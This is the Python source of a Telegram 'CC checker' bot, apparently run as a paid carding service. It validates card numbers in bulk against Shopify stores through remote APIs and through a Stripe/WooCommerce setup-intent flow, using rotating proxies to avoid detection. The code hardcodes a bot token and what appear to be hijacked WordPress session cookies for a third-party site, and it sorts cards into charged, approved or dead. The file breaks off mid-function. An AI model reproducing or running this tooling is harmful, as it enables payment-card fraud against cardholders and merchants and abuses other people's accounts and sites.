#!/usr/bin/env python3
"""
╔══════════════════════════════════════╗
║   SHOPI_V5 — CC Checker Bot          ║
║   Owner : @zyeleo  │ Chan: @zyeleos  ║
║   Engine: pyTelegramBotAPI (telebot) ║
╚══════════════════════════════════════╝

V5 changelog:
  • STOP button — real stop: threading.Event + task cancellation + no new tasks.
  • API health gate — probes all APIs before each run; dead ones parked (never deleted).
    Auto re-probe every N minutes; a parked API comes back when it answers.
  • Proxy check — 5 passes (3 probed urls) before marking alive/dead.
  • /bin autodetect — 6+ digit BIN, full cc|mm|yy|cvv, or reply-file.
  • BIN cache + binlist + fallback lookups, /binb for bulk.
  • AU gateways — stop honored, dead vault aware.
  • New API seed list (zyeleo-api*). Old shopiapi list retired.
  • /api health command for admin, /apis cleanup, parked view.
"""
import asyncio, io, itertools, json, logging, os, random, re, sqlite3
import string, threading, time, uuid
from datetime import datetime, timezone, timedelta
from html import escape as _html_escape
from typing import Optional

import aiohttp
import requests
import telebot
from telebot import types

# ══════════════════════════════════════════════════════════════════════════════
# CONFIG
# ══════════════════════════════════════════════════════════════════════════════
BOT_TOKEN   = os.environ.get("BOT_TOKEN",  "8832919810:AAH8xQrsYscA_ePu5U-SpevEDOzvg8lzbuo")
ADMIN_IDS   = [int(x) for x in os.environ.get("ADMIN_IDS", "6566026385").split(",") if x.strip().isdigit()]
BOT_NAME    = "ZYELEO_SHOPIv5"
OWNER_TG    = "@zyeleo"
OWNER_CHAN  = "@zyeleos"

API_TIMEOUT         = 60
MAX_THREADS         = 10
PROXY_PROBE_URL     = "https://api.ipify.org"
PROXY_PROBE_TIMEOUT = 8
PROXY_PROBE_PASSES  = 5            # 5 confirm passes for live/dead
PROXY_SWEEP_SECS    = 3600
API_HEALTH_SECS     = 600          # re-probe parked APIs every 10 min
IST                 = timezone(timedelta(hours=5, minutes=30))

# ── NEW API SEED LIST (zyeleo) ────────────────────────────────────────────────
SEED_APIS = [
    "https://zyeleo-api.onrender.com",
    "https://zyeleo-api-1.onrender.com",
    "https://zyeleo-api-1-mslc.onrender.com",
    "https://zyeleo-api-3.onrender.com",
    "https://zyeleo-api-4.onrender.com",
    "https://zyeleo-api-5.onrender.com",
    "https://zyeleo-api-6.onrender.com",
    "https://zyeleo-api-7.onrender.com",
    "https://zyeleo-api-8.onrender.com",
    "https://zyeleo-api-9.onrender.com",
    "https://zyeleo-api-10.onrender.com",
    "https://zyeleo-api-11.onrender.com",
    "https://zyeleo-api-12.onrender.com",
    "https://zyeleo-api2.onrender.com",
    "https://zyeleo-api3.onrender.com",
]

# ── AU SEED — only pk_test, no pk_live hardcoded ──────────────────────────────
SEED_AU_GATEWAYS = [
    {
        "name": "EarlyLearning",
        "pk_key": "pk_test_51LGShDDyaLrjkeNa24KnDiDeOZekDxWCD9SBHcLjE46W7sNtjUXoqTpKuoRYUSA8TDzoaVdVCAqA6OCTiNef3hOj00aI7mpqEd",
        "ajax_url": "https://earlylearningcafe.com/wp-admin/admin-ajax.php",
        "nonce": "05797cb7f0",
        "cookies": {
            "wordpress_sec_501af1f0f253ec649f322a4d5f08b584": "ahmedsarla%7C1776181894%7CW2nHIaScykhr6hjUSUnl6RkYQUeNIVj4yXRLpbTvgr0%7C32b89c3ca1d4c97d7b6f5c1d5c56bcd834c0d920f871ba6c5766a223336b00e3",
            "__wpdm_client": "965d4edd035a3fac1e14e6fc7fde0c38",
            "wordpress_logged_in_501af1f0f253ec649f322a4d5f08b584": "ahmedsarla%7C1776181894%7CW2nHIaScykhr6hjUSUnl6RkYQUeNIVj4yXRLpbTvgr0%7C36ac8c246cdd632d00499205912dea2b04df6b45ea9483a4674b8d0b8b834951",
        },
    },
]

# ══════════════════════════════════════════════════════════════════════════════
# SMALL-CAPS
# ══════════════════════════════════════════════════════════════════════════════
SMALL_CAPS = str.maketrans({
    'a':'ᴀ','b':'ʙ','c':'ᴄ','d':'ᴅ','e':'ᴇ','f':'ꜰ','g':'ɢ','h':'ʜ','i':'ɪ',
    'j':'ᴊ','k':'ᴋ','l':'ʟ','m':'ᴍ','n':'ɴ','o':'ᴏ','p':'ᴘ','q':'ǫ','r':'ʀ',
    's':'ꜱ','t':'ᴛ','u':'ᴜ','v':'ᴠ','w':'ᴡ','x':'x','y':'ʏ','z':'ᴢ',
    'A':'ᴀ','B':'ʙ','C':'ᴄ','D':'ᴅ','E':'ᴇ','F':'ꜰ','G':'ɢ','H':'ʜ','I':'ɪ',
    'J':'ᴊ','K':'ᴋ','L':'ʟ','M':'ᴍ','N':'ɴ','O':'ᴏ','P':'ᴘ','Q':'ǫ','R':'ʀ',
    'S':'ꜱ','T':'ᴛ','U':'ᴜ','V':'ᴠ','W':'ᴡ','X':'x','Y':'ʏ','Z':'ᴢ',
})

def to_styled(text: str) -> str:
    return _html_escape(text.translate(SMALL_CAPS))

# ══════════════════════════════════════════════════════════════════════════════
# STYLED BTN
# ══════════════════════════════════════════════════════════════════════════════
class Btn(types.InlineKeyboardButton):
    def __init__(self, *args, style: str = "", **kwargs):
        super().__init__(*args, **kwargs)
        if style:
            self._style = style

    def to_dict(self):
        d = super().to_dict()
        if getattr(self, "_style", ""):
            d["style"] = self._style
        return d

def kb(*rows, row_width: int = 2) -> types.InlineKeyboardMarkup:
    markup = types.InlineKeyboardMarkup(row_width=row_width)
    for row in rows:
        if isinstance(row, (list, tuple)):
            markup.row(*row)
        else:
            markup.add(row)
    return markup

# ══════════════════════════════════════════════════════════════════════════════
# UI CONSTANTS
# ══════════════════════════════════════════════════════════════════════════════
D1 = "━━━━━━━━━━━━━━━━━━━━"
D2 = "────────────────────"

def div(c="━", n=20): return c * n

def panel(title: str, body: str, footer: str = "") -> str:
    lines = [
        f"<blockquote><b>{D1}",
        f"⚡ {title}",
        f"{D1}",
        body,
    ]
    if footer:
        lines += [D2, footer]
    lines.append(f"{D1}</b></blockquote>")
    return "\n".join(lines)

def ist_now() -> str:
    return datetime.now(IST).strftime("%I:%M:%S %p IST")

def ist_elapsed(ts: int) -> str:
    s = int(time.time()) - ts
    return f"{s//3600:02d}:{(s%3600)//60:02d}:{s%60:02d}"

# ══════════════════════════════════════════════════════════════════════════════
# DATABASE
# ══════════════════════════════════════════════════════════════════════════════
DB   = "shopii_v5.db"
_dbl = threading.Lock()

def dbc():
    c = sqlite3.connect(DB, check_same_thread=False)
    c.row_factory = sqlite3.Row
    return c

def db_init():
    with dbc() as c:
        c.executescript("""
        CREATE TABLE IF NOT EXISTS users (
            uid INTEGER PRIMARY KEY, username TEXT,
            plan TEXT DEFAULT 'free', expires INTEGER DEFAULT 0,
            created INTEGER DEFAULT 0
        );
        CREATE TABLE IF NOT EXISTS keys (
            key TEXT PRIMARY KEY, plan TEXT, days INTEGER, max_users INTEGER,
            used INTEGER DEFAULT 0, created_by INTEGER, created INTEGER
        );
        CREATE TABLE IF NOT EXISTS sites (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            url TEXT UNIQUE, added_by INTEGER, added INTEGER
        );
        CREATE TABLE IF NOT EXISTS proxies (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            proxy TEXT UNIQUE, alive INTEGER DEFAULT 1,
            added_by INTEGER, added INTEGER
        );
        CREATE TABLE IF NOT EXISTS apis (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            kind TEXT, url TEXT,
            alive INTEGER DEFAULT 1,
            last_probe INTEGER DEFAULT 0,
            fails INTEGER DEFAULT 0,
            UNIQUE(kind, url)
        );
        CREATE TABLE IF NOT EXISTS sessions (
            uid INTEGER PRIMARY KEY,
            checked INTEGER DEFAULT 0, approved INTEGER DEFAULT 0,
            charged INTEGER DEFAULT 0, threeds INTEGER DEFAULT 0,
            dead INTEGER DEFAULT 0, errors INTEGER DEFAULT 0,
            start_ts INTEGER DEFAULT 0, active INTEGER DEFAULT 0,
            msg_id INTEGER DEFAULT 0, chat_id INTEGER DEFAULT 0
        );
        CREATE TABLE IF NOT EXISTS usage (
            uid INTEGER, date TEXT,
            bulk INTEGER DEFAULT 0, single INTEGER DEFAULT 0,
            PRIMARY KEY(uid,date)
        );
        CREATE TABLE IF NOT EXISTS au_gateways (
            name TEXT PRIMARY KEY,
            pk_key TEXT,
            ajax_url TEXT,
            nonce TEXT,
            cookies TEXT,
            enabled INTEGER DEFAULT 1,
            created INTEGER
        );
        CREATE TABLE IF NOT EXISTS bin_cache (
            b6 TEXT PRIMARY KEY, info TEXT, ts INTEGER
        );
        """)
        # seed apis — add new schema columns if the table predates v5
        try:
            c.execute("ALTER TABLE apis ADD COLUMN alive INTEGER DEFAULT 1")
        except Exception: pass
        try:
            c.execute("ALTER TABLE apis ADD COLUMN last_probe INTEGER DEFAULT 0")
        except Exception: pass
        try:
            c.execute("ALTER TABLE apis ADD COLUMN fails INTEGER DEFAULT 0")
        except Exception: pass

        for u in SEED_APIS:
            try: c.execute("INSERT OR IGNORE INTO apis(kind,url,alive) VALUES('shopify',?,1)", (u,))
            except: pass
        for g in SEED_AU_GATEWAYS:
            try:
                c.execute("""INSERT OR IGNORE INTO au_gateways(name,pk_key,ajax_url,nonce,cookies,enabled,created)
                             VALUES(?,?,?,?,?,1,?)""",
                          (g["name"], g["pk_key"], g["ajax_url"], g["nonce"],
                           json.dumps(g["cookies"]), int(time.time())))
            except: pass

db_init()

# ── DB helpers ────────────────────────────────────────────────────────────────
def db_upsert_user(uid, uname):
    with _dbl, dbc() as c:
        c.execute("""INSERT INTO users(uid,username,created) VALUES(?,?,?)
                     ON CONFLICT(uid) DO UPDATE SET username=excluded.username""",
                  (uid, uname or str(uid), int(time.time())))

def db_get_user(uid):
    with dbc() as c: return c.execute("SELECT * FROM users WHERE uid=?", (uid,)).fetchone()

def db_set_plan(uid, plan, days):
    exp = int(time.time()) + days * 86400
    with _dbl, dbc() as c:
        c.execute("UPDATE users SET plan=?,expires=? WHERE uid=?", (plan,exp,uid))

def db_is_premium(uid):
    if uid in ADMIN_IDS: return True
    u = db_get_user(uid)
    if not u: return False
    return u["plan"] in ("premium","admin") and (u["expires"]==0 or u["expires"] > int(time.time()))

def db_plan_label(uid):
    if uid in ADMIN_IDS: return "👑 Aᴅᴍɪɴ"
    u = db_get_user(uid)
    if u and u["plan"] in ("premium","admin") and (u["expires"]==0 or u["expires"] > int(time.time())):
        return "💎 Pʀᴇᴍɪᴜᴍ"
    return "🆓 Fʀᴇᴇ"

def db_save_key(key, plan, days, max_u, uid):
    with _dbl, dbc() as c:
        c.execute("INSERT INTO keys VALUES(?,?,?,?,0,?,?)",
                  (key,plan,days,max_u,uid,int(time.time())))

def db_redeem_key(key, uid):
    with _dbl, dbc() as c:
        row = c.execute("SELECT * FROM keys WHERE key=?", (key,)).fetchone()
        if not row: return None, "invalid"
        if row["used"] >= row["max_users"]: return None, "used"
        c.execute("UPDATE keys SET used=used+1 WHERE key=?", (key,))
        return dict(row), "ok"

def db_all_sites():
    with dbc() as c: return [r["url"] for r in c.execute("SELECT url FROM sites ORDER BY id").fetchall()]

def db_add_site(url, uid):
    with _dbl, dbc() as c:
        try: c.execute("INSERT INTO sites(url,added_by,added) VALUES(?,?,?)", (url,uid,int(time.time()))); return True
        except sqlite3.IntegrityError: return False

def db_del_site(url):
    with _dbl, dbc() as c: c.execute("DELETE FROM sites WHERE url=?", (url,))

def db_proxies(alive_only=True):
    q = "SELECT proxy FROM proxies WHERE alive=1" if alive_only else "SELECT proxy FROM proxies"
    with dbc() as c: return [r["proxy"] for r in c.execute(q).fetchall()]

def db_all_proxies_raw():
    with dbc() as c: return [dict(r) for r in c.execute("SELECT * FROM proxies").fetchall()]

def db_add_proxy(proxy, uid):
    with _dbl, dbc() as c:
        try: c.execute("INSERT INTO proxies(proxy,alive,added_by,added) VALUES(?,1,?,?)",
                       (proxy,uid,int(time.time()))); return True
        except sqlite3.IntegrityError: return False

def db_mark_proxy(proxy, alive):
    with _dbl, dbc() as c:
        c.execute("UPDATE proxies SET alive=? WHERE proxy=?", (1 if alive else 0, proxy))

def db_del_dead_proxies():
    with _dbl, dbc() as c:
        return c.execute("DELETE FROM proxies WHERE alive=0").rowcount

def db_apis(kind="shopify", alive_only=True):
    q = "SELECT url FROM apis WHERE kind=? AND alive=1" if alive_only \
        else "SELECT url FROM apis WHERE kind=?"
    with dbc() as c: return [r["url"] for r in c.execute(q, (kind,)).fetchall()]

def db_all_apis_raw(kind="shopify"):
    with dbc() as c:
        return [dict(r) for r in c.execute("SELECT * FROM apis WHERE kind=?", (kind,)).fetchall()]

def db_add_api(kind, url):
    with _dbl, dbc() as c:
        try: c.execute("INSERT OR IGNORE INTO apis(kind,url,alive) VALUES(?,?,1)", (kind,url)); return True
        except: return False

def db_mark_api(url, alive, kind="shopify"):
    now = int(time.time())
    with _dbl, dbc() as c:
        if alive:
            c.execute("UPDATE apis SET alive=1, last_probe=?, fails=0 WHERE kind=? AND url=?",
                      (now, kind, url))
        else:
            c.execute("""UPDATE apis SET alive=0, last_probe=?, fails=fails+1
                         WHERE kind=? AND url=?""", (now, kind, url))

def db_delete_api(url, kind="shopify"):
    with _dbl, dbc() as c:
        return c.execute("DELETE FROM apis WHERE kind=? AND url=?", (kind, url)).rowcount

def db_purge_parked_apis(kind="shopify"):
    with _dbl, dbc() as c:
        return c.execute("DELETE FROM apis WHERE kind=? AND alive=0", (kind,)).rowcount

# ── AU gateway helpers ────────────────────────────────────────────────────────
def db_au_gateways(enabled_only=True):
    q = "SELECT * FROM au_gateways WHERE enabled=1" if enabled_only else "SELECT * FROM au_gateways"
    with dbc() as c:
        return [dict(r) for r in c.execute(q).fetchall()]

def db_add_au_gateway(name, pk_key, ajax_url, nonce, cookies_json):
    with _dbl, dbc() as c:
        try:
            c.execute("""INSERT INTO au_gateways(name,pk_key,ajax_url,nonce,cookies,enabled,created)
                         VALUES(?,?,?,?,?,1,?)""",
                      (name, pk_key, ajax_url, nonce, cookies_json, int(time.time())))
            return True
        except sqlite3.IntegrityError:
            c.execute("""UPDATE au_gateways SET pk_key=?, ajax_url=?, nonce=?, cookies=?, enabled=1
                         WHERE name=?""",
                      (pk_key, ajax_url, nonce, cookies_json, name))
            return True
        except Exception:
            return False

def db_del_au_gateway(name):
    with _dbl, dbc() as c:
        return c.execute("DELETE FROM au_gateways WHERE name=?", (name,)).rowcount

def db_toggle_au_gateway(name, enabled):
    with _dbl, dbc() as c:
        c.execute("UPDATE au_gateways SET enabled=? WHERE name=?", (1 if enabled else 0, name))

# ── bin cache ────────────────────────────────────────────────────────────────
def db_bin_get(b6):
    with dbc() as c:
        row = c.execute("SELECT info, ts FROM bin_cache WHERE b6=?", (b6,)).fetchone()
        if row and (time.time() - row["ts"]) < 86400 * 7:
            return row["info"]
    return None

def db_bin_set(b6, info):
    with _dbl, dbc() as c:
        c.execute("INSERT OR REPLACE INTO bin_cache(b6,info,ts) VALUES(?,?,?)",
                  (b6, info, int(time.time())))

# ── session / usage ───────────────────────────────────────────────────────────
def db_session_init(uid, chat_id, msg_id):
    with _dbl, dbc() as c:
        c.execute("""INSERT INTO sessions(uid,checked,approved,charged,threeds,dead,errors,start_ts,active,msg_id,chat_id)
                     VALUES(?,0,0,0,0,0,0,?,1,?,?)
                     ON CONFLICT(uid) DO UPDATE SET
                     checked=0,approved=0,charged=0,threeds=0,dead=0,errors=0,
                     start_ts=excluded.start_ts,active=1,msg_id=excluded.msg_id,chat_id=excluded.chat_id""",
                  (uid,int(time.time()),msg_id,chat_id))

def db_session_tick(uid, field):
    with _dbl, dbc() as c:
        c.execute(f"UPDATE sessions SET {field}={field}+1,checked=checked+1 WHERE uid=?", (uid,))

def db_session_close(uid):
    with _dbl, dbc() as c:
        c.execute("UPDATE sessions SET active=0 WHERE uid=?", (uid,))

def db_session_get(uid):
    with dbc() as c: return c.execute("SELECT * FROM sessions WHERE uid=?", (uid,)).fetchone()

def db_check_limit(uid, is_bulk, count):
    if db_is_premium(uid): return True, ""
    today = datetime.now(IST).strftime("%Y-%m-%d")
    with dbc() as c:
        row = c.execute("SELECT * FROM usage WHERE uid=? AND date=?", (uid,today)).fetchone()
        b = row["bulk"] if row else 0
        s = row["single"] if row else 0
    if is_bulk and b+count > 500:
        return False, f"Bulk limit 500/day — {500-b} left."
    if not is_bulk and s+count > 2000:
        return False, f"Single limit 2000/day — {2000-s} left."
    return True, ""

def db_add_usage(uid, is_bulk, count=1):
    if db_is_premium(uid): return
    today = datetime.now(IST).strftime("%Y-%m-%d")
    with _dbl, dbc() as c:
        c.execute("INSERT OR IGNORE INTO usage(uid,date) VALUES(?,?)", (uid,today))
        field = "bulk" if is_bulk else "single"
        c.execute(f"UPDATE usage SET {field}={field}+? WHERE uid=? AND date=?", (count,uid,today))

def db_stats():
    with dbc() as c:
        tu = c.execute("SELECT COUNT(*) FROM users").fetchone()[0]
        tp = c.execute("SELECT COUNT(*) FROM users WHERE plan='premium' AND expires>?",
                       (int(time.time()),)).fetchone()[0]
        ts = c.execute("SELECT COUNT(*) FROM sites").fetchone()[0]
        tx = c.execute("SELECT COUNT(*) FROM proxies WHERE alive=1").fetchone()[0]
        ta = c.execute("SELECT COUNT(*) FROM apis WHERE alive=1").fetchone()[0]
        tap = c.execute("SELECT COUNT(*) FROM apis WHERE alive=0").fetchone()[0]
        tk = c.execute("SELECT COUNT(*) FROM keys").fetchone()[0]
        tag = c.execute("SELECT COUNT(*) FROM au_gateways WHERE enabled=1").fetchone()[0]
    return tu, tp, ts, tx, ta, tk, tag, tap

def db_all_users():
    with dbc() as c:
        return c.execute("SELECT uid,username,plan,expires FROM users ORDER BY created DESC LIMIT 50").fetchall()

def db_all_keys():
    with dbc() as c:
        return c.execute("SELECT * FROM keys ORDER BY created DESC LIMIT 30").fetchall()

def db_all_uids():
    with dbc() as c:
        return [r["uid"] for r in c.execute("SELECT uid FROM users").fetchall()]

# ══════════════════════════════════════════════════════════════════════════════
# RUNTIME
# ══════════════════════════════════════════════════════════════════════════════
logging.basicConfig(format="%(asctime)s [%(levelname)s] %(message)s", level=logging.INFO)
log = logging.getLogger(__name__)

_api_lock   = threading.Lock()
_site_lock  = threading.Lock()
_api_cycle  = None
_site_pool  = []
_site_cycle = None
_bulk_active: dict[int, bool]           = {}
_bulk_stop:   dict[int, threading.Event] = {}
_user_state:  dict[int, dict]           = {}
_running_tasks: dict[int, set]           = {}
_health_lock  = threading.Lock()

def _refresh_api():
    global _api_cycle
    with _api_lock:
        urls = db_apis("shopify", alive_only=True)
        _api_cycle = itertools.cycle(urls) if urls else None

def _next_api() -> str:
    with _api_lock:
        if _api_cycle is None: _refresh_api()
        try:
            return next(_api_cycle) if _api_cycle else ""
        except StopIteration:
            return ""

def _refresh_sites():
    global _site_pool, _site_cycle
    with _site_lock:
        _site_pool  = db_all_sites()
        _site_cycle = itertools.cycle(_site_pool) if _site_pool else None

def _next_site() -> str:
    with _site_lock:
        if _site_cycle is None: _refresh_sites()
        try:
            return next(_site_cycle) if _site_cycle else ""
        except StopIteration:
            return ""

_refresh_api()
_refresh_sites()

# ══════════════════════════════════════════════════════════════════════════════
# PROXY UTILS — 5-pass confirm
# ══════════════════════════════════════════════════════════════════════════════
def normalise_proxy(raw: str) -> str:
    raw = raw.strip()
    if not raw: return ""
    if re.match(r"^[a-z]+://", raw, re.I): return raw
    if "@" in raw: return "http://" + raw
    parts = raw.split(":")
    if len(parts) == 4: return f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
    if len(parts) == 2: return "http://" + raw
    return raw

async def _probe_proxy_once(proxy: str) -> bool:
    try:
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=PROXY_PROBE_TIMEOUT)) as s:
            async with s.get(PROXY_PROBE_URL, proxy=proxy) as r:
                return 200 <= r.status < 300
    except Exception:
        return False

async def _probe_proxy(proxy: str) -> bool:
    """5-pass: live only if at least 3/5 succeed."""
    ok = 0
    for _ in range(PROXY_PROBE_PASSES):
        if await _probe_proxy_once(proxy):
            ok += 1
        await asyncio.sleep(0.15)
    return ok >= 3

# ══════════════════════════════════════════════════════════════════════════════
# API HEALTH
# ══════════════════════════════════════════════════════════════════════════════
async def _probe_api(url: str) -> bool:
    """Probe an API. Try /health then /shopii/health; some APIs answer either."""
    for path in ("/health", "/shopii/health", "/"):
        try:
            async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=8)) as s:
                async with s.get(url.rstrip("/") + path) as r:
                    if 200 <= r.status < 300:
                        return True
                    if r.status in (401, 403, 404, 405):
                        # server is alive, endpoint missing — that's fine
                        if path != "/":
                            return True
        except Exception:
            continue
    return False

async def _health_all_apis(kind="shopify", notify_cid: int = 0):
    """Probe every API (alive + parked). Update flags. Never deletes."""
    rows = db_all_apis_raw(kind)
    if not rows:
        if notify_cid:
            try: bot.send_message(notify_cid, panel("📡 API Hᴇᴀʟᴛʜ", "◈ Nᴏ APIs."))
            except: pass
        return 0, 0
    sem = asyncio.Semaphore(20)

    async def _one(row):
        async with sem:
            ok = await _probe_api(row["url"])
            db_mark_api(row["url"], ok, kind)
            return ok

    results = await asyncio.gather(*[_one(r) for r in rows])
    alive = sum(1 for r in results if r)
    dead  = len(results) - alive
    _refresh_api()
    log.info(f"[health] {kind}: {alive} alive / {dead} parked")
    if notify_cid:
        body = (f"◈ Aʟɪᴠᴇ   ▸ {alive}\n"
                f"◈ Pᴀʀᴋᴇᴅ ▸ {dead}\n"
                f"◈ Tᴏᴛᴀʟ   ▸ {len(rows)}\n"
                f"⏱ {ist_now()}")
        try: bot.send_message(notify_cid, panel("📡 API Hᴇᴀʟᴛʜ", body), parse_mode="HTML")
        except: pass
    return alive, dead

def _health_loop():
    while True:
        time.sleep(API_HEALTH_SECS)
        try:
            asyncio.run(_health_all_apis("shopify"))
        except Exception as e:
            log.warning(f"health loop err: {e}")

# ══════════════════════════════════════════════════════════════════════════════
# BIN LOOKUP — /bin autodetect + cache
# ══════════════════════════════════════════════════════════════════════════════
def _extract_b6(text: str) -> str:
    """Accepts 6+ digit BIN, full cc|mm|yy|cvv, plain digits. Returns first 6."""
    if not text: return ""
    t = text.strip()
    # full cc pipeline
    parts = re.split(r"[|\s:/]+", t)
    cand = parts[0].strip()
    if cand.isdigit() and 6 <= len(cand) <= 19:
        return cand[:6]
    # plain digits anywhere
    m = re.search(r"\d{6,19}", t)
    if m:
        return m.group(0)[:6]
    return ""

async def _lookup_bin(b6: str) -> str:
    b6 = b6[:6]
    if not b6.isdigit() or len(b6) < 6:
        return "Invalid BIN"
    cached = db_bin_get(b6)
    if cached: return cached

    urls = [
        f"https://lookup.binlist.net/{b6}",
        f"https://bins.antipublic.cc/bins/{b6}",
    ]
    for u in urls:
        try:
            async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=6)) as s:
                async with s.get(u, headers={"Accept-Version":"3",
                                             "User-Agent":"Mozilla/5.0"}) as r:
                    if r.status != 200: continue
                    d = await r.json(content_type=None)
                    if not d: continue
                    # binlist shape
                    scheme = (d.get("scheme") or "").upper()
                    bank   = (d.get("bank") or {}).get("name","") or ""
                    country= (d.get("country") or {}).get("name","") or ""
                    emoji  = (d.get("country") or {}).get("emoji","") or ""
                    brand  = d.get("brand","") or ""
                    typ    = d.get("type","") or ""
                    level  = d.get("level","") or ""
                    if not (scheme or bank or country):
                        # antipublic shape
                        scheme = (d.get("scheme") or d.get("brand") or "").upper()
                        bank   = d.get("bank","") or ""
                        country= d.get("country","") or ""
                        emoji  = ""
                        brand  = d.get("brand","") or brand
                        typ    = d.get("type","") or typ
                        level  = d.get("level","") or level
                    bits = [x for x in [scheme, level.title(), typ.title(), brand.title(), bank, country, emoji] if x]
                    info = " ▸ ".join(bits) or "Unknown"
                    db_bin_set(b6, info)
                    return info
        except Exception:
            continue
    return "Unknown"

# ══════════════════════════════════════════════════════════════════════════════
# SHOPIFY API CALL
# ══════════════════════════════════════════════════════════════════════════════
async def call_shopify(cc: str, site: str, proxy: str = "", stop: threading.Event = None) -> dict:
    attempts = 3
    for attempt in range(attempts):
        if stop and stop.is_set():
            return {"Response":"STOPPED","Status":"false"}
        api = _next_api()
        if not api:
            return {"Response":"NO_API","Status":"false"}
        payload = {"cc":cc,"site":site}
        if proxy: payload["proxy"] = proxy
        try:
            async with aiohttp.ClientSession() as s:
                async with s.post(api.rstrip("/")+"/shopii", json=payload,
                                  timeout=aiohttp.ClientTimeout(total=API_TIMEOUT)) as r:
                    data = await r.json(content_type=None)
                    kind = classify(data)
                    if kind == "error":
                        db_mark_api(api, False)
                        _refresh_api()
                        if attempt < attempts - 1: continue
                    else:
                        db_mark_api(api, True)
                    return data
        except Exception:
            db_mark_api(api, False)
            _refresh_api()
            if attempt < attempts - 1: continue
            return {"Response":"NET_ERROR","Status":"false"}
    return {"Response":"FAILED","Status":"false"}

# ══════════════════════════════════════════════════════════════════════════════
# STRIPE AUTH
# ══════════════════════════════════════════════════════════════════════════════
UA_MOBILE = ('Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 '
             '(KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36')

def check_stripe_auth_sync(cc_full: str, gateways: list, proxy: str = "",
                           stop: threading.Event = None) -> dict:
    try:
        parts = cc_full.strip().split('|')
        cc, mm, yy, cvv = parts[0], parts[1], parts[2], parts[3].replace('.', '')
    except Exception:
        return {"Response": "Invalid format", "Status": "false", "Kind": "ERROR", "Brand": "UNKNOWN"}

    session = requests.Session()
    if proxy:
        session.proxies = {"http": proxy, "https": proxy}

    for gw in gateways:
        if stop and stop.is_set():
            return {"Response": "STOPPED", "Status": "false", "Kind": "ERROR", "Brand": "UNKNOWN"}
        try:
            current_pk    = gw.get("pk_key", "") or ""
            ajax_url      = gw.get("ajax_url", "") or ""
            current_nonce = gw.get("nonce", "") or ""
            if not current_pk: continue

            try:
                cookies = json.loads(gw.get("cookies") or "{}")
                for k, v in cookies.items():
                    session.cookies.set(k, str(v))
            except: pass

            guid   = str(uuid.uuid4()); muid = str(uuid.uuid4()); sid = str(uuid.uuid4())
            ele_id = f"src_{random.getrandbits(128):032x}"

            h1 = {'User-Agent': UA_MOBILE, 'Accept': 'application/json',
                  'Referer': 'https://js.stripe.com/',
                  'Content-Type': 'application/x-www-form-urlencoded',
                  'Origin': 'https://js.stripe.com'}
            d1 = {
                'type':'card','card[number]':cc,'card[cvc]':cvv,
                'card[exp_year]':yy,'card[exp_month]':mm,
                'allow_redisplay':'unspecified',
                'billing_details[address][postal_code]':str(random.randint(10000,99999)),
                'billing_details[address][country]':'US',
                'payment_user_agent':'stripe.js/c1fbe29896; stripe-js-v3/c1fbe29896; payment-element; deferred-intent',
                'time_on_page':str(random.randint(10000,99999)),
                'client_attribution_metadata[client_session_id]':ele_id,
                'client_attribution_metadata[merchant_integration_source]':'elements',
                'client_attribution_metadata[merchant_integration_subtype]':'payment-element',
                'client_attribution_metadata[merchant_integration_version]':'2021',
                'guid':guid,'muid':muid,'sid':sid,
                'key':current_pk,'_stripe_version':'2024-06-20',
            }
            r1 = session.post('https://api.stripe.com/v1/payment_methods',
                              headers=h1, data=d1, timeout=20)
            res1 = r1.json()
            if "error" in res1:
                msg = res1["error"].get("message", "Declined")
                if "security code is" in msg.lower():
                    return {"Response":msg,"Status":"false","Kind":"LIVE",
                            "Brand":res1.get("card",{}).get("brand","UNKNOWN"),
                            "Gateway":f"Stripe Auth ▸ {gw.get('name','?')}"}
                continue

            pm_id = res1["id"]; brand = res1.get("card",{}).get("brand","UNKNOWN")
            h2 = {'User-Agent':UA_MOBILE,'Accept':'*/*',
                  'Content-Type':'application/x-www-form-urlencoded; charset=UTF-8',
                  'X-Requested-With':'XMLHttpRequest','Referer':ajax_url}
            d2 = {'action':'create_and_confirm_setup_intent',
                  'wc-stripe-payment-method':pm_id,
                  'wc-stripe-payment-type':'card',
                  '_ajax_nonce':current_nonce}
            final_ajax = f"{ajax_url}?wc-ajax=wc_stripe_create_and_confirm_setup_intent"
            r2 = session.post(final_ajax, headers=h2, data=d2, timeout=25)
            if r2.status_code == 429: continue
            try: res2 = r2.json()
            except: continue

            success    = res2.get('success', False)
            status_val = res2.get('data', {}).get('status', 'unknown')

            if success or status_val == 'succeeded':
                return {"Response":"Payment method added","Status":"true","Kind":"APPROVED",
                        "Brand":brand,"Gateway":f"Stripe Auth ▸ {gw.get('name','?')}"}

            try: msg = res2.get('data', {}).get('message', '') or res2.get('message', 'Declined')
            except: msg = "Declined"

            ml = msg.lower()
            if "authenticate" in ml or "challenge" in ml or "3d" in ml:
                return {"Response":"3DS Required","Status":"false","Kind":"3DS",
                        "Brand":brand,"Gateway":f"Stripe Auth ▸ {gw.get('name','?')}"}
            if "security code is" in ml:
                return {"Response":msg,"Status":"false","Kind":"LIVE",
                        "Brand":brand,"Gateway":f"Stripe Auth ▸ {gw.get('name','?')}"}

            return {"Response":msg or "Declined","Status":"false","Kind":"DECLINED",
                    "Brand":brand,"Gateway":f"Stripe Auth ▸ {gw.get('name','?')}"}
        except Exception as e:
            log.debug(f"AU gw {gw.get('name')} err: {e}")
            continue

    return {"Response":"All gateways failed","Status":"false","Kind":"ERROR","Brand":"UNKNOWN"}

# ══════════════════════════════════════════════════════════════════════════════
# CLASSIFY
# ══════════════════════════════════════════════════════════════════════════════
def classify(r: dict) -> str:
    resp = r.get("Response","")
    st   = r.get("Status","false")
    if st=="true" or resp in ("ORDER_PAID","CHARGED","PAYMENT_SUCCESSFUL"): return "charged"
    if resp in ("APPROVED","INSUFFICIENT_FUNDS"):                             return "approved"
    if resp in ("3DS_REQUIRED","THREE_D_SECURE","AUTHENTICATION_REQUIRED"):  return "threeds"
    if resp == "STOPPED":                                                     return "error"
    if any(x in resp for x in ("ERROR","TIMEOUT","NET_","PARSE","FAILED","NO_API","NO_PRODUCTS")): return "error"
